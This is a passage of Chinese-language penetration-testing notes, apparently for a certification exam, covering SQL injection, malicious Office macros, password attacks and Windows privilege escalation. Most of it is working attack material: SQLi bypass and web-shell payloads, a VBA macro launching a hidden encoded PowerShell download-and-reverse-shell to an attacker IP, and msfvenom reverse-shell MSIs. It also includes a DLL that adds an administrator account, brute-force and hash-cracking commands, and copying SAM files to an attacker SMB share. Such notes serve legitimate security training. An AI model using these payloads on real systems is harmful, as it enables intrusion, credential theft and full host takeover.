  rlwrap -cAr nc -lvnp <PORT>
  ```
- 若 Ctrl+C 不小心把 shell 斷掉，重新接 shell 後再做一次升級流程；重要機器建議先補第二個 listener/shell。

### SQL Injection (SQLi)
- **檢測與繞過 (Authentication Bypass)**:
    - Login 頁面測試:
      ```sql
      admin' or '1'='1
      admin' -- -
      ' or 1=1 --
      " or 1=1 #
      ```
- **手動 Union Based (MySQL)**:
    1. **判斷欄位數**: `ORDER BY 1` (正常) -> `ORDER BY 10` (報錯) -> 二元搜尋法找到正確數量。
    2. **確認顯示位**: `UNION SELECT 1, 2, 3, 4 -- -` (看頁面顯示哪個數字)。
    3. **撈取資訊**:
        - `UNION SELECT 1, USER(), DATABASE(), VERSION() -- -`
        - `UNION SELECT 1,2,3,4,...,GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=DATABASE() -- -`
        - `UNION SELECT 1,2,3,4,...,GROUP_CONCAT(column_name) FROM information_schema.columns WHERE table_name='users' -- -`
- **從 SQL 到 RCE (Web Shell)**:
    - **MySQL (寫入檔案)**:
      需有寫入權限 (File Priv) 且知道絕對路徑。
      ```sql
      ' UNION SELECT "<?php system($_GET['cmd']); ?>", null INTO OUTFILE "/var/www/html/shell.php" -- -
      ```
    - **MSSQL (xp_cmdshell)**:
      需具備足夠 DB 權限（常見為 sysadmin）才可開啟 cmdshell 執行指令。
      ```sql
      EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
      EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
      EXEC xp_cmdshell 'whoami';
      ```
    - **Impacket mssqlclient (已知帳密連線)**:
      當你已經獲得資料庫帳號密碼時使用。
      ```bash
      impacket-mssqlclient <DOMAIN>/<USER>:<PASSWORD>@<IP> -windows-auth
      ```
      > 連線後可直接輸入 `enable_xp_cmdshell` 開啟指令執行功能，接著輸入 `xp_cmdshell whoami`。
- **手動 SQLi 流程**:
    1. 用 Burp Repeater 固定 request，逐步測 `'`, `"`, `)`, `--`, `#` 與 time-based payload。
    2. 判斷 DBMS：MySQL 常見 `SLEEP(5)`，MSSQL 常見 `WAITFOR DELAY '0:0:5'`。
    3. 先確認欄位數與顯示位，再讀 `version/database/user`，最後才碰帳密表或寫檔/RCE。
    4. 若拿到 DB 帳密，優先用原生 client 或 `impacket-mssqlclient` 登入，手動執行 `xp_cmdshell` 或查資料。

---

<a id="sec-3"></a>

## 3. 客戶端攻擊 (Client-Side Attacks)

### Windows Office VBA Macro
- **建立惡意 Macro**:
    1. 開啟 Excel 或 Word，按 `ALT + F11` 進入 VBA 編輯器。
    2. 插入新模組 (Insert > Module)。
    3. 貼上以下範例程式碼 (修改 `<IP>` 和 `<PORT>` 為你的攻擊機資訊)：
      ```vba
      Sub AutoOpen()
          Dim strCmd As String
          strCmd = "powershell -NoP -NonI -W Hidden -Exec Bypass -EncodedCommand " & _
                    "<Base64_Payload>"
          Call Shell(strCmd, vbHide)
          ' OR CreateObject("Wscript.Shell").Run strCmd
      End Sub
      ```
    4. 將 `<Base64_Payload>` 替換為你產生的 PowerShell Base64 Payload (見下方說明)。
    5. 儲存檔案為啟用巨集的格式 (如 `.docm` 或 `.xlsm`)。
- **Word 文件格式差異**
   - `.doc`:
       * 舊版 Word 文件格式 (Word 97-2003)。
       * 可包含 VBA Macro。
   - `.docx`:
       * 新版 Word 文件格式 (Word 2007 及以後版本)。
       * 基於 Open XML 標準，本質上是一個壓縮檔 (可嘗試將副檔名改為 .zip 解壓縮查看內容)。
       * 不包含 VBA Macro (除非轉換為 .docm 或其他 Macro 啟用格式)。
   - `.docm`:
       * 新版 Word 文件格式 (Word 2007 及以後版本)。
       * 基於 Open XML 標準。
       * 專門用於包含 VBA Macro 的 Word 文件。
- **PowerShell Base64 Payload 注意事項**:
    - **編碼格式**: PowerShell 的 `-EncodedCommand` 參數所接收的 Base64 字串，其原始內容必須是 **UTF-16LE** (Little-Endian Unicode) 編碼。
    - **常見錯誤**: 若使用 UTF-8 編碼後的字串進行 Base64 轉換，Payload 會無法執行。這是因為 PowerShell 預設支援的 Base64 是針對 UTF-16LE 字符集的。
    - **Linux 下產生正確 Payload 的指令範例**:
      ```bash
      # 將指令轉換為 UTF-16LE 並進行 Base64 編碼
      echo -n "IEX(New-Object Net.WebClient).DownloadString('http://<IP>/powercat.ps1');powercat -c <IP> -p <PORT> -e powershell" | iconv -t utf-16le | base64 -w 0
      ```

### .Library-ms WebDAV Attack
> 可用情境：題目明確是 client-side attack，或環境明確有會開檔的目標使用者。不要搭配 Responder poisoning / NBNS / LLMNR spoofing。

- **用途**: `.library-ms` 讓受害者用 Windows Explorer 連到我們的 WebDAV share；share 裡放 `.lnk`，讓使用者點擊後執行 reverse shell。
- **Kali 開 WebDAV**:
  ```bash
  mkdir -p /tmp/webdav
  wsgidav --host=0.0.0.0 --port=80 --root=/tmp/webdav --auth=anonymous
  ```
- **`.library-ms` 核心欄位**:
  ```xml
  <url>http://<KALI_IP></url>
  ```
  其餘 XML 結構照課程模板，重點是 URL 指向你的 WebDAV server。

### WebDAV .LNK Reverse Shell
> 使用條件：題目有明確 client-side 目標或可預期的使用者開檔互動。

- **建立 `.lnk` 的核心想法**:
  - 目標路徑指向 PowerShell/cmd payload。
  - payload 從 Kali 下載 `powercat.ps1` 或執行簡單 reverse shell。
  - `.lnk` 放在 WebDAV root，搭配 `.library-ms` 引導使用者打開。
- **Kali 準備 listener**:
  ```bash
  rlwrap -cAr nc -lvnp <PORT>
  ```
- **判斷成功**: 收到互動式 shell 後，立刻執行 `whoami`, `hostname`, `ipconfig`，並補第二個普通 shell；不要做持久化。

---

<a id="sec-4"></a>

## 4. Antivirus Evasion (防毒軟體規避)

> 考場優先使用簡單、可解釋、可截圖重現的 payload。

### 考試原則
- 優先調整 payload 形態與傳輸方式，不走複雜規避工具鏈。
- 優先使用簡單 payload：PowerShell one-liner、`msfvenom` 一般 shell、web shell、已知 RCE 手動命令。
- 若 payload 被擋，先換傳輸方式、路徑、編碼、檔名或改用 LoLBins。
- 不要把考試或客戶環境 payload 上傳到 VirusTotal。
- 不做持久化、服務註冊、Run key、PPID spoofing 等不必要動作；拿 proof 和可重現報告優先。

---

<a id="sec-5"></a>

## 5. 密碼攻擊 (Password Attacks)

### 5.0 憑證分類與回噴流程

先判斷手上的資料類型，再選驗證方式；不要把所有 hash 都拿去同一個工具，也不要一看到帳號就高速爆破。

| 資料 | 第一個動作 | 主要工具 / 形式 | 重要限制 |
| :--- | :--- | :--- | :--- |
| username，沒有密碼 | 先找設定檔、metadata、弱密碼線索 | targeted test；最後才 Hydra | 注意 lockout、不要用大字典掃 AD |
| 一組明文帳密 | credential stuffing | SMB、WinRM、RDP、SSH、Web、DB | 分清 domain / local context |
| users + 少量常見密碼 | password spraying | NetExec / kerbrute | 先確認 password policy 與 lockout |
| NTLM hash | Pass-the-Hash | NetExec、evil-winrm、Impacket | hash 必須屬於可登入且有目標權限的帳號 |
| Net-NTLMv2 | 離線破解 | `hashcat -m 5600` | 不能直接 PtH；不可由 poisoning 取得 |
| DCC2 / MSCache | 離線破解 | `hashcat -m 2100` | 不能直接 PtH，破解後才回測 |
| Kerberoast / AS-REP hash | 離線破解 | `-m 13100` / `-m 18200` | 成功的是明文密碼，不是直接登入票據 |
| SSH private key | 先修權限，再測登入 | `chmod 600`、`ssh -i`、`ssh2john` | 有 passphrase 才需要破解 |

**通用回噴清單：**

```text
SMB shares → WinRM → RDP → SSH → FTP → Web login → MSSQL/MySQL → AD LDAP/Kerberos
```

每次測試都記錄 `success / valid but no admin / service unavailable / wrong context`，否則很容易把同一組 credentials 重複試在錯的協議上。

### 線上爆破 (Hydra)
> 先確認是否有帳號鎖定風險。AD 環境用 Password Spraying，不要對單一帳號高速爆破。

- **SSH/RDP 爆破**:
  ```bash
  # -t 4 代表執行緒，SSH 建議設低一點以免目標崩潰或被封鎖
  hydra -L users.txt -P rockyou.txt <IP> ssh -t 4
  ```
- **HTTP Post Form (實戰格式範例)**:
  ```bash
  # 格式: "<URL>:<Form_Params>:<Error_Message>"
  hydra -l admin -P passwords.txt <IP> http-post-form "/login.php:user=^USER^&pass=^PASS^:Login failed"
  ```

### Net-NTLMv2 Capture 與破解 (Responder 安全界線)
Responder 屬於 allowed tool；poisoning/spoofing 不允許。

| 情境 | 考試判斷 |
| :--- | :--- |
| 目標因 client-side 題目、`.library-ms`、文件或明確互動而連到 `\\<KALI_IP>\share` / `http://<KALI_IP>` | 可用，屬 direct auth capture |
| 你回應 LLMNR/NBNS/mDNS 廣播，假裝自己是某個被查詢的主機名 | 不可用，這是 poisoning/spoofing |
| 用 poisoning 抓到的 Net-NTLMv2 再 relay | 不可用 |
| 只想確認是否有廣播流量 | 只做被動觀察，不回應、不投毒 |

**安全流程（direct auth capture）**
1. 題目或攻擊鏈必須能合理讓目標「明確連到你的 IP/URL」，例如 `\\<KALI_IP>\share` 或 `.library-ms` 指向 `http://<KALI_IP>`。
2. 若使用 Responder，先確認 LLMNR/NBNS/mDNS poisoning 關閉；不要用預設投毒模式。
3. 抓到 Net-NTLMv2 後只做離線破解：
   ```bash
   hashcat -m 5600 netntlmv2.hash /usr/share/wordlists/rockyou.txt
   ```
4. 破解出的明文密碼再回到正常流程：SMB/WinRM/RDP/Web login、Password Spray、AD 枚舉。

**判斷口訣**: 只接受目標明確連到你的 IP/URL；不回應廣播、不假冒被查詢主機名。

### 離線破解 (John & Hashcat)
#### 1. Hashcat 常用模式對照表 (考試必備)
| 類型 | 模式 (-m) | 來源工具 |
| :--- | :--- | :--- |
| **NTLM (Windows 本地 SAM)** | 1000 | Mimikatz, Secretsdump |
| **DCC2 / MSCache v2 (Cached Domain Logon)** | 2100 | Secretsdump |
| **Net-NTLMv2 (網路攔截)** | 5600 | Direct auth capture |
| **Kerberoasting (TGS)** | 13100 | GetUserSPNs, Rubeus |
| **AS-REP Roasting** | 18200 | GetNPUsers, Rubeus |
| **KeePass (Database)** | 13400 | keepass2john |
| **SSH 私鑰 (Passphrase)** | 22921 | ssh2john |
| **ZIP 壓縮檔** | 17225 | zip2john |

#### 2. SSH 私鑰 Passphrase (John)
`ssh2john` 轉出來的 hash 有時 hashcat 會判斷格式有問題；遇到 SSH private key passphrase，直接用 john 通常比較順。

轉 hash：
```bash
ssh2john id_rsa > id_rsa.hash
```

如果 Kali 沒有 `ssh2john` 指令，改用腳本：
```bash
python3 /usr/share/john/ssh2john.py id_rsa > id_rsa.hash
```

爆破：
```bash
john --wordlist=/usr/share/wordlists/rockyou.txt id_rsa.hash
```

查看結果：
```bash
john --show id_rsa.hash
```

成功後修權限再登入：
```bash
chmod 600 id_rsa
ssh -i id_rsa user@<TARGET_IP>
```

#### 3. DCC2 / MSCache v2 (Cached Domain Logon)
`secretsdump` 顯示 `Dumping cached domain logon information` 時，通常會得到 DCC2/MSCache v2。這是網域使用者曾登入本機後留下的快取登入資料，**只能離線破解，不能直接 Pass-the-Hash**。

建議檔案只放 `$DCC2...` hash 本體：
```text
$DCC2$10240#alice#0123456789abcdef0123456789abcdef
$DCC2$10240#bob#fedcba9876543210fedcba9876543210
```

破解：
```bash
hashcat -m 2100 dcc2.txt /usr/share/wordlists/rockyou.txt
```

若保留 `secretsdump` 原始前綴，格式常像這樣：
```text
LAB/alice:$DCC2$10240#alice#0123456789abcdef0123456789abcdef
LAB/bob:$DCC2$10240#bob#fedcba9876543210fedcba9876543210
```

這時要加 `--username`：
```bash
hashcat -m 2100 --username cached.txt /usr/share/wordlists/rockyou.txt
```

注意：
- `10240` 是 iteration count，保留原樣。
- `#alice#` 是 salt 的一部分，通常就是 username；不要改大小寫或改名。
- 破解成功後才會得到明文密碼，再拿去測 SMB/WinRM/RDP/MSSQL/Web login。

#### 4. Windows 憑證攻擊核心概念
- **NTLM Hash**: 存於 SAM 或 LSASS。**可破解，可直接用於 Pass-the-Hash (PtH)**。
- **Net-NTLMv2**: 網路傳輸中截獲。**可破解，不可用於 PtH，但可用於 Relay 攻擊**。
- **DCC2 / MSCache v2**: 本機 cached domain logon。**可破解，不可直接 PtH**；主要價值是還原明文密碼與確認哪些網域帳號登入過這台。

---

<a id="sec-6"></a>

## 6. 權限提升 (Privilege Escalation)

### 6.0 提權決策卡（先跑基線，再追高價值線索）

拿到低權限 shell 後，不要先盲找 exploit。先確認身分、架構、程序、服務、排程、可寫路徑與憑證，再依下表選最短驗證路徑。

| 線索 | 先確認 | 成立後主線 | 失敗時 fallback | 必留證據 |
| :--- | :--- | :--- | :--- | :--- |
| Linux `sudo -l` 有免密或特殊 binary | `sudo -l`、核對允許參數 | 查 GTFOBins，先取得 root shell | SUID、capabilities、cron | `sudo -l` 與 root shell |
| Linux 可寫 cron / script / working directory | `cat /etc/crontab`、`ls -la`、`ps`、檢查 ACL | 只替換已確認由高權限執行的檔案 | systemd、服務、PATH、備份檔 | cron 設定、檔案權限、提權輸出 |
| Windows `SeImpersonatePrivilege` / `SeAssignPrimaryTokenPrivilege` | `whoami /priv`、OS/架構、服務上下文 | 依相容性試 PrintSpoofer、GodPotato、SigmaPotato | 服務 binary、排程、憑證 | `whoami /priv` 與 SYSTEM shell |
| Windows 高權限服務執行檔或目錄可寫 | `sc qc`、`icacls`、確認執行帳號 | 備份原檔、替換 payload、重啟服務 | DLL hijack、unquoted path | service config、ACL、替換與成功 shell |
| Windows 排程執行檔或其父目錄可寫 | `schtasks /query /fo LIST /v`、`icacls` | 僅在確認高權限執行後替換，等待或觸發任務 | 搜尋其他 task/service、history/config | task path、ACL、觸發結果 |
| 設定檔、history、binary、registry 有 credentials | `grep` / `strings` / history / `reg query` | 驗證到 SMB、WinRM、RDP、SSH、DB | hash cracking、SAM/LSA dump | 憑證來源與成功登入 |
| 只看到 localhost 高權限服務 | `ss -lntp` / `netstat -ano`、程序命令列 | 用 SSH/Chisel/Ligolo 做 local port forward | 回到本機枚舉，不把「open」當成可直接攻擊 | listener、轉發與服務輸出 |

**Linux 基線：**
```bash
id; hostname; ip addr; uname -a
sudo -l
ps auxwwf; ss -lntp
find / -type f -perm -4000 2>/dev/null
getcap -r / 2>/dev/null
cat /etc/crontab; ls -la /etc/cron.*
```

**Windows 基線：**
```powershell
whoami /all
hostname
systeminfo
ipconfig /all
Get-CimInstance Win32_Service | select Name,State,StartName,PathName
schtasks /query /fo LIST /v
```

### Windows 權限提升 (Windows Privilege Escalation)

在取得 Windows 的一般使用者 Shell 後，首要目標是進行本地資訊枚舉，找出系統設定錯誤、過期軟體或敏感資訊，以提升至 Administrator 或 SYSTEM 權限。

#### 0. 實用檔案傳輸技巧
在提權或後滲透階段，經常需要上傳工具或下載檔案。

- **evil-winrm 上傳 / 下載**:
  已經透過 WinRM 取得 shell 時，`evil-winrm` 內建檔案傳輸指令，適合快速丟工具或拉 loot。
  ```powershell
  upload /path/to/local/tool.exe C:\Windows\Temp\tool.exe
  download C:\Users\<USER>\Desktop\local.txt ./local.txt
  ```

- **SMB 伺服器 (Authenticated SMB2)**:
  現代 Windows 常阻擋匿名存取，建議設定帳密。
  1. **Kali 啟動**: `sudo impacket-smbserver share . -smb2support -username test -password test`
  2. **Windows 使用**: 
     `net use \\<KALI_IP>\share /user:test test`
     `copy \\<KALI_IP>\share\tool.exe .`
     `copy SAM \\<KALI_IP>\share\SAM`

- **PowerShell 下載**:
  `iwr -uri http://<KALI_IP>/tool.exe -OutFile tool.exe`

- **Certutil (被攔截風險高)**:
  `certutil -urlcache -f http://<KALI_IP>/tool.exe tool.exe`

- **內網主機透過跳板機傳回 Kali (Ligolo listener + Raven)**:
  當內網 target 無法直接連回 Kali，但可以連到 pivot host 時，讓 Ligolo 在 pivot host 開 listener，轉回 Kali 本機的 Raven upload server。
  ```bash
  # Kali：開 HTTP upload 接收端
  raven -p 8000

  # Ligolo proxy console：在 pivot host 的 0.0.0.0:6767 開 listener，轉回 Kali 127.0.0.1:8000
  [Agent : <PIVOT>] » listener_add --addr 0.0.0.0:6767 --to 127.0.0.1:8000 --tcp
  listener_list
  ```
  Windows target 端：
  ```powershell
  Import-Module .\PSUpload.ps1
  Invoke-FileUpload -File C:\windows.old\windows\system32\SAM -Uri http://<PIVOT_IP_SEEN_BY_TARGET>:6767/upload
  ```

#### Windows 1. 自動化枚舉腳本 (Automated Enumeration Scripts)
使用自動化工具是最高效的第一步，它們能快速找出常見的提權向量。

- **WinPEAS**: 最全面的枚舉工具之一，會以顏色標示出潛在的提權路徑。
  ```powershell
  # 執行 exe 版本
  winpeas.exe
  # 若輸出沒有顏色，執行以下指令修正 Console
  REG ADD HKCU\Console /v VirtualTerminalLevel /t REG_DWORD /d 1 
  ```

- **Seatbelt**: GhostPack 系列工具之一，用於快速檢查主機安全狀態，找出設定錯誤。
  ```powershell
  # 執行所有檢查
  Seatbelt.exe -group=all
  ```
- **JAWS (Just Another Windows Privesc Scanner)**: PowerShell 腳本，用於枚舉常見的提權向量。
  ```powershell
  powershell -ep bypass
  Import-Module .\JAWS.ps1
  Get-Information
  ```
- **PowerUp**: PowerSploit 框架的一部分，專門尋找服務相關的提權機會。
  ```powershell
  powershell -ep bypass
  Import-Module .\PowerUp.ps1
  Invoke-AllChecks
  ```
  
#### 2. 手動枚舉與資訊挖掘 (Manual Enumeration & Information Gathering)
在執行自動化腳本後，針對性地手動檢查，可以更深入地理解系統狀態並發現獨特的提權向量。

**A. 身份與權限 (Identity & Privileges)**
- `whoami`: 確認目前使用者。
- `whoami /groups`: 顯示目前使用者的群組成員身份與 SID。
- `whoami /priv`: **(極重要)** 顯示目前使用者的權限 (Token Privileges)。尋找如 `SeImpersonatePrivilege`, `SeBackupPrivilege`, `SeTakeOwnershipPrivilege` 等高風險權限。
- `net user <username>`: 查看本機或網域使用者的詳細資訊，包括所屬群組。**特別注意 `net user Administrator` 的資訊。**
- `Get-LocalUser`: 列出所有本地使用者。
- `Get-LocalGroup`: 列出所有本地群組。
- `Get-LocalGroupMember <GroupName>`: 查看本地群組的成員 (如 `Administrators`, `Remote Desktop Users`)。
- `icacls "<path>"`: 檢查檔案或目錄的存取控制列表 (ACL)，確認是否有不安全的寫入權限。
- `runas /user:Administrator cmd`: **(常用)** 以其他使用者身份執行指令，通常用於測試已知密碼或繞過某些權限限制。

**B. 挖掘敏感資訊 (Digging for Sensitive Info)**
- **環境變數**:
  ```powershell
  # 列出所有環境變數，尋找可能的敏感資訊 (如 PATH 中的可寫目錄、含密碼的變數等)
  dir env:
  ```
- **尋找特定檔案**:
  ```powershell
  # 在 C 槽遞迴尋找特定副檔名的檔案 (例如憑證、設定檔、密碼庫等)
  Get-ChildItem -Path C:\ -Include *.txt,*.ini,*.kdbx -File -Recurse -ErrorAction SilentlyContinue
  ```
- **Strings 挖掘明文憑證**:
  - 用途: 檢查非標準執行檔中是否硬編碼了帳密。
  - `strings.exe <filename.exe>` (Windows 可下載 Sysinternals 版本，Linux 直接內建)。
- **查看 PowerShell 歷史紀錄**:
  ```powershell
  # 預設歷史紀錄檔位置
  cat (Get-PSReadlineOption).HistorySavePath
  C:\Users\XX\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
  ```
- **Registry 敏感資料搜尋**:
  - 用途: Windows registry 常留下 autologon、PuTTY/WinSCP/VNC/RDP、服務設定與應用程式設定。拿到低權 shell 後，除了翻檔案，也要查 registry。
  - PuTTY 通常不保存 SSH 密碼，但會保存 session 名稱、目標主機、使用者、port forward 與 proxy 相關設定；可用來找內網目標、帳號命名規則與密碼重用線索。
  ```powershell
  # PuTTY sessions: session 名稱、HostName、UserName、PortNumber、PortForwardings 等
  reg query "HKCU\Software\SimonTatham\PuTTY\Sessions"
  reg query "HKCU\Software\SimonTatham\PuTTY\Sessions" /s

  # WinSCP sessions: 常見於 workstation，可能包含帳號與保存過的密碼/連線資訊
  reg query "HKCU\Software\Martin Prikryl\WinSCP 2\Sessions" /s

  # Windows AutoLogon: 若存在 DefaultUserName / DefaultPassword，優先回噴 SMB/WinRM/RDP
  reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"

  # RDP 連線紀錄: 找曾經連過的主機與使用者痕跡
  reg query "HKCU\Software\Microsoft\Terminal Server Client\Servers" /s
  reg query "HKCU\Software\Microsoft\Terminal Server Client\Default" /s

  # 常見 VNC 密碼位置: 多數為加密/弱加密，拿到後可離線解或查工具
  reg query "HKLM\SOFTWARE\RealVNC" /s
  reg query "HKLM\SOFTWARE\TightVNC" /s
  reg query "HKCU\Software\TightVNC" /s
  ```
  ```powershell
  # 粗暴關鍵字搜尋，輸出很多；可先限定 HKCU，再視時間跑 HKLM
  reg query HKCU /f password /t REG_SZ /s
  reg query HKCU /f pass /t REG_SZ /s
  reg query HKCU /f pwd /t REG_SZ /s
  reg query HKCU /f user /t REG_SZ /s
  reg query HKLM /f password /t REG_SZ /s
  ```
  - 找到任何 `user/password/host` 組合後，立刻加入 loot 表並回測: SMB (`nxc smb`)、WinRM (`evil-winrm`)、RDP (`xfreerdp3`)、SSH、Web login、DB。
- **已安裝的應用程式**:
  ```powershell
  # 尋找可能存在漏洞的舊版軟體 (32-bit & 64-bit)
  Get-ItemProperty "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\*" | select displayname, displayversion
  Get-ItemProperty "HKLM:\SOFTWARE\Wow6432Node\Microsoft\Windows\CurrentVersion\Uninstall\*" | select displayname, displayversion
  ```

**C. 系統與網路狀態 (System & Network State)**
- `systeminfo`: 獲取 OS 版本、Hotfix 安裝情況，用於尋找 Kernel Exploit。
- `ipconfig /all`: 詳細的網路配置資訊。
- `route print`: 顯示路由表。
- `netstat -ano`: 查看網路連線、監聽的 Port 以及對應的 Process ID (PID)。`netstat -anp TCP | find "<PORT>"` 可過濾特定 Port。
- `Get-Process`: 查看執行中的行程。
- `Get-CimInstance -ClassName win32_service | Select Name,State,PathName #| Where-Object {$_.State -like 'Running'}`: 取得所有服務的名稱、狀態與執行路徑。
- `net view`: 列出網域中的電腦或 SMB 共享。
- `net view \\<COMPUTER-NAME>`: 查看指定電腦的 SMB 共享。
- **AlwaysInstallElevated**: 如果系統管理員設定了這個 GPO，任何使用者都能以 SYSTEM 權限安裝 MSI 檔案。
  1. **檢查註冊表**:
     ```powershell
     reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
     reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
     ```
  2. **製作惡意 MSI 並執行**: 如果兩個鍵值都存在且為 `1`，即可利用。
     ```bash
     # 在 Kali 上用 msfvenom 製作 MSI payload
     msfvenom -p windows/x64/shell_reverse_tcp LHOST=<ATTACKER_IP/Iface> LPORT=<PORT> -f msi -o malicious.msi
     ```
     ```powershell
     # 在目標機器上以無介面模式安裝
     msiexec /i C:\temp\malicious.msi /quiet
     ```

**D. 其他實用指令 (Other Useful Commands)**
- **遠端桌面連線 (RDP)**:
  ```powershell
  # 從 Linux 攻擊機連接 RDP (針對 4K 螢幕與 Kali Hidpi 顯示調整)
  xfreerdp3 /h:1600 /w:2560 /scale:180 /u:'USER' /p:'PASSWORD' /v:<IP>
  xfreerdp3 /h:1600 /w:2560 /scale:180 /u:'USER' /p:'PASSWORD' /d:'DOMAIN' /v:<IP>
  ```
- **檔案操作**:
  ```powershell
  # 遞迴複製資料夾 A 到資料夾 B
  Copy-Item C:\path\to\A H:\B -Recurse -Force
  ```
  ```powershell
  # 列出目錄內容，並顯示檔案內容
  Get-ChildItem -Path "C:\Users\diana\Documents" | ForEach-Object { Write-Host "Contents of $($_.Name):"; Get-Content $_.FullName; Write-Host "-------------------------" }
  ```
- **惡意腳本執行**:
  ```powershell
  # 從攻擊機下載並執行 PowerShell 腳本 (常用於執行 WinPEAS 等工具)
  powershell -ep bypass -c "iex(iwr -uri <IP>/script.ps1 -usebasicparsing)"
  ```
#### 3. 服務與排程任務提權 (Services & Scheduled Tasks)

##### A. Unquoted Service Paths (未引號的服務路徑)
當服務的執行路徑包含空格且沒有被引號包起來時，Windows 會嘗試解析路徑中的每個空格。例如 `C:\Program Files\Some Service\service.exe`，系統會依序嘗試執行 `C:\Program.exe`、`C:\Program Files\Some.exe`。如果我們能在這些路徑上傳惡意程式，就能劫持服務執行流程。

1. **尋找**:
   ```powershell
   wmic service get name,displayname,pathname,startmode | findstr /i /v "c:\windows\\" | findstr /i /v '\"'
   ```
2. **檢查權限**: 使用 `icacls` 檢查對路徑中的目錄是否有寫入權限。
   ```powershell
   icacls "C:\Program Files\Some Service"
   ```
3. **利用**: 將惡意程式 (如 `nc.exe` 或 reverse shell payload) 命名為 `Some.exe` 並放到 `C:\Program Files\` 下，然後重啟服務。
   ```powershell
   sc.exe stop "Some Service"
   sc.exe start "Some Service"
   ```
   PowerUp 也能自動化此過程： `Invoke-AllChecks` -> `Write-ServiceBinary -Name 'VulnSvc' -Path 'C:\Program Files\Some.exe'`

##### B. Insecure Service Permissions (不安全的服務權限)
如果目前使用者對某個以高權限運行的服務執行檔有寫入權限，可以直接替換它。

1. **尋找**: PowerUp 的 `Get-ModifiableServiceFile` 或手動用 `icacls` 檢查。
2. **利用**:
   ```powershell
   # 確認服務
   sc.exe qc VulnSvc
   # 停止服務
   sc.exe stop VulnSvc
   # 💡 注意: `sc stop` 為較低階指令，對權限和服務名稱 (Service Name) 要求較嚴格。若無法停止服務，可嘗試使用 `net stop <服務顯示名稱>`。
   # 例如: net stop "Windows Defender Antivirus Network Inspection Service"

   # 備份原始檔案
   move C:\path\to\service.exe C:\path\to\service.exe.bak
   # 上傳你的 payload.exe 並命名為 service.exe
   copy C:\temp\payload.exe C:\path\to\service.exe
   # 啟動服務
   sc.exe start VulnSvc
   ```

##### C. DLL Hijacking (DLL 劫持)
當一個高權限應用程式嘗試載入一個不存在的 DLL 時，如果我們能在它尋找的路徑中植入同名的惡意 DLL，就能讓它載入我們的程式碼。

1. **尋找**: 使用 `procmon.exe` (Process Monitor)，設定 Filter 如下：
   - `Process Name` is `vuln-process.exe`
   - `Result` is `NAME NOT FOUND`
   - `Path` ends with `.dll`
2. **製作惡意 DLL**:
   ```c
   // malicious.c
   #include <windows.h>
   
   BOOL APIENTRY DllMain(HANDLE hModule, DWORD ul_reason_for_call, LPVOID lpReserved) {
       if (ul_reason_for_call == DLL_PROCESS_ATTACH) {
           system("cmd.exe /k net user hacker password /add");
           system("cmd.exe /k net localgroup administrators hacker /add");
       }
       return TRUE;
   }
   ```
3. **編譯與放置**:
   ```bash
   # 在 Kali 上編譯
   x86_64-w64-mingw32-gcc malicious.c -shared -o hijack.dll
   ```
   將 `hijack.dll` 放到 `procmon` 顯示的路徑下，然後重啟應用程式或服務。

##### D. Scheduled Tasks (排程任務)
檢查系統中以高權限執行的排程任務，若其執行的腳本或程式我們可以修改，即可提權。

1. **尋找**:
   ```powershell
   schtasks /query /fo LIST /v
   Get-ScheduledTask
   ```
2. **檢查權限**: `icacls` 檢查對目標檔案的權限。
3. **利用**: 替換檔案並等待任務執行。

#### 4. 利用已知漏洞與特權 (Exploits and Privileges)

- **Kernel Exploits**:
  - 根據 `systeminfo` 的結果，使用 `searchsploit` 或 Google 尋找對應版本的內核漏洞 (e.g., Dirty Potato, etc.)。

- **Token Abuse (SeImpersonate / SeAssignPrimaryToken)**
  - 如果 `whoami /priv` 顯示有 `SeImpersonatePrivilege` 或 `SeAssignPrimaryTokenPrivilege`，通常代表可以利用 "Potato" 系列漏洞提權至 SYSTEM。
  - **PrintSpoofer**: 是一個常見且穩定的利用工具。
    ```powershell
    # 執行後會得到一個 SYSTEM 權限的 PowerShell
    .\PrintSpoofer64.exe -i -c powershell.exe
    ```

#### 5. Windows 高頻提權路徑：快速判斷與 fallback

**A. `SeImpersonatePrivilege`：先確認上下文，再選 Potato 工具**

```powershell
whoami /priv
sc.exe query spooler
systeminfo | findstr /B /C:"OS Name" /C:"OS Version" /C:"System Type"
```

- 優先用已在練習中驗證過的工具：`PrintSpoofer64.exe`、`GodPotato-NET4.exe`、`SigmaPotato.exe`。
- 不要把「有 privilege」直接等同於必定成功；確認架構、.NET 版本、服務上下文、Print Spooler/其他可用條件與 payload 回連方向。
- 反向 shell 不穩時，先用 `cmd.exe /c whoami` 或寫檔確認 SYSTEM，再建立正式 shell。
- 某個 Potato 失敗時，先換相容工具或 bind shell，再回到服務 binary / 排程路徑，不要反覆重跑同一個 payload。

```powershell
# 例：命令執行型 Potato；實際參數先看工具 --help
.\GodPotato-NET4.exe -cmd "cmd.exe /c whoami > C:\Windows\Temp\proof-user.txt"

# 例：SigmaPotato 直接建立回連 shell
.\SigmaPotato.exe --revshell <LHOST> <LPORT>
```

**B. Writable service binary：確認「誰執行」比看到可寫更重要**

```powershell
sc.exe qc <SERVICE_NAME>
icacls "<SERVICE_BINARY>"
icacls "<SERVICE_DIRECTORY>"
```

確認服務以 `SYSTEM` / Administrator 執行、目前帳號能修改 binary 或父目錄後，才備份原檔、替換、停止/啟動服務。優先記錄原始檔名與路徑，避免把可寫但不會被高權限執行的檔案當成提權點。

**C. Scheduled task / 自動化 binary：看不到 task 名稱也不要漏掉可寫路徑**

```powershell
schtasks /query /fo LIST /v
icacls C:\TEMP
icacls C:\path\to\backup.exe
```

若 task 明確執行可寫檔案，或練習中已觀察到高權限程序週期性執行該檔案，才替換 payload；等待或觸發後確認 `whoami`。不要只因為資料夾可寫就盲目替換未知 executable。

**D. Credentials 優先於 kernel exploit**

```powershell
Get-Content (Get-PSReadlineOption).HistorySavePath -ErrorAction SilentlyContinue
strings.exe .\<SUSPECT_BINARY>.exe | findstr /i "pass pwd password user admin"
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall /s
```

